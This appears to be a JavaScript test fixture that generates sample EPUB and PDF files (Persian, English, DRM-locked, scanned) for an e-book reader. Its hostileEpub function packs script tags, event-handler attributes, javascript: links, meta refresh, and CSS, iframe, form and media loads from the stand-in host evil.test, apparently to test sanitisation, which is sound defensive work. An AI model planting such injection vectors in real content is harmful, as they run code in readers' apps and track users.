import { strToU8, zipSync } from "fflate";

const FA = "کتاب خواندن فقط جمع کردن اطلاعات نیست؛ گفت‌وگویی آرام میان نویسنده و خواننده است. هر صفحه پرسشی تازه می‌سازد و خواننده با قلم خود پاسخ می‌دهد. ";
const EN = "Reading is a slow conversation between a writer and a reader. Every page asks a new question, and the margin is where the answer begins. ";

const xhtml = (title, body, head = "") =>
  `<?xml version="1.0" encoding="utf-8"?><html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>${title}</title>${head}</head><body class="b">${body}</body></html>`;

export function epub({ title, author, lang, dir, chapters, extra = {}, head = "" }) {
  const items = chapters.map((_, i) => `<item id="c${i}" href="text/c${i}.xhtml" media-type="application/xhtml+xml"/>`).join("");
  const files = {
    mimetype: "application/epub+zip",
    "META-INF/container.xml": `<container xmlns="urn:oasis:names:tc:opendocument:xmlns:container" version="1.0"><rootfiles><rootfile full-path="OEBPS/book.opf" media-type="application/oebps-package+xml"/></rootfiles></container>`,
    "OEBPS/book.opf": `<package xmlns="http://www.idpf.org/2007/opf" version="3.0"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>${title}</dc:title><dc:creator>${author}</dc:creator><dc:language>${lang}</dc:language></metadata><manifest><item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>${items}</manifest><spine page-progression-direction="${dir}">${chapters.map((_, i) => `<itemref idref="c${i}"/>`).join("")}</spine></package>`,
    "OEBPS/nav.xhtml": xhtml("nav", `<nav epub:type="toc"><ol>${chapters.map((c, i) => `<li><a href="text/c${i}.xhtml#h${i}">${c.title}</a></li>`).join("")}</ol></nav>`),
    ...Object.fromEntries(chapters.map((c, i) => [`OEBPS/text/c${i}.xhtml`, xhtml(c.title, `<h2 id="h${i}">${c.title}</h2>${c.body}`, head)])),
    ...extra,
  };
  return Buffer.from(zipSync(Object.fromEntries(Object.entries(files).map(([k, v]) => [k, typeof v === "string" ? strToU8(v) : v]))));
}

const paras = (t, n) => Array.from({ length: n }, (_, i) => `<p>${t.repeat(3 + (i % 3))}</p>`).join("");

export const persianEpub = () =>
  epub({
    title: "آیین خواندن", author: "نویسندهٔ نمونه", lang: "fa", dir: "rtl",
    chapters: [
      { title: "فصل اول", body: `<p>جملهٔ نشان‌دار آغاز کتاب.</p>${paras(FA, 14)}` },
      { title: "فصل دوم", body: `${paras(FA, 10)}<p>در این‌جا <b>كتاب‌هاي تاريخي</b> با حروف عربی آمده است.</p>${paras(FA, 6)}` },
      { title: "فصل سوم", body: `<p>واژهٔ <span lang="en">phenomenology</span> در متن فارسی.</p>${paras(FA, 3)}` },
    ],
  });
export const englishEpub = () =>
  epub({ title: "The Quiet Page", author: "Sample Author", lang: "en", dir: "ltr", chapters: [{ title: "One", body: paras(EN, 14) }, { title: "Two", body: paras(EN, 8) }] });

/** Every way a book could try to run code or call home. */
export const hostileEpub = () =>
  epub({
    title: "Hostile", author: "x", lang: "en", dir: "ltr",
    head: `<script>window.pwned=1</script><link rel="stylesheet" href="../bad.css"/><link rel="stylesheet" href="http://evil.test/a.css"/><meta http-equiv="refresh" content="0;url=http://evil.test/"/>`,
    chapters: [{
      title: "Trap",
      body: `<p id="keep">Text that must stay.</p><script>window.pwned=2</script><img src="x.png" onerror="window.pwned=3"/><img src="http://evil.test/track.gif"/>
        <iframe src="http://evil.test/"></iframe><a href="javascript:window.pwned=4" id="js">link</a><p style="background:url(http://evil.test/b.png);position:fixed;top:0;text-align:center" id="styled">styled</p>
        <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" onload="window.pwned=5"><script>window.pwned=6</script><image href="http://evil.test/c.png"/></svg>
        <object data="http://evil.test/o"></object><video src="http://evil.test/v" autoplay="autoplay"></video><form action="http://evil.test/"><input name="q"/></form>`,
    }],
    extra: { "OEBPS/bad.css": `@import url(http://evil.test/i.css); @font-face{font-family:E;src:url(http://evil.test/f.woff)} body{font-family:E;background:url(http://evil.test/bg.png)} .reader-bar{display:none!important} * {background-image:url(http://evil.test/s.png)}` },
  });
export const drmEpub = () =>
  epub({ title: "Locked", author: "x", lang: "en", dir: "ltr", chapters: [{ title: "1", body: "<p>x</p>" }], extra: { "META-INF/encryption.xml": `<encryption xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><EncryptedData xmlns="http://www.w3.org/2001/04/xmlenc#"><EncryptionMethod Algorithm="http://www.w3.org/2001/04/xmlenc#aes128-cbc"/><CipherData><CipherReference URI="OEBPS/text/c0.xhtml"/></CipherData></EncryptedData></encryption>` } });

export async function pdfs(browser) {
  const page = await browser.newPage();
  const make = async (html) => {
    await page.setContent(html);
    return page.pdf({ width: "420px", height: "600px", printBackground: true });
  };
  const wrap = (dir, title, pages) =>
    `<html dir="${dir}"><head><title>${title}</title><style>body{font:18px/1.8 serif;margin:36px}section{break-after:page}</style></head><body>${pages.map((p) => `<section>${p}</section>`).join("")}</body></html>`;
  const english = await make(wrap("ltr", "Margins", [1, 2, 3, 4].map((n) => `<h1>Chapter ${n}</h1><p>The marked sentence of page ${n} sits here.</p><p>${EN.repeat(3)}</p>`)));
  const persian = await make(wrap("rtl", "حاشیه‌نویسی", [1, 2, 3].map((n) => `<h1>فصل ${n}</h1><p>${FA.repeat(3)}</p>`)));
  const scanned = await make(`<body style="margin:0"><canvas id="c" width="800" height="1100" style="width:400px"></canvas><script>const x=c.getContext('2d');x.fillStyle='#f4ecd8';x.fillRect(0,0,800,1100);x.fillStyle='#222';x.font='40px serif';for(let i=0;i<18;i++)x.fillText('scanned line '+i,80,100+i*52);const i=new Image();i.src=c.toDataURL();i.width=400;c.replaceWith(i)</script></body>`);
  await page.close();
  return { english, persian, scanned };
}
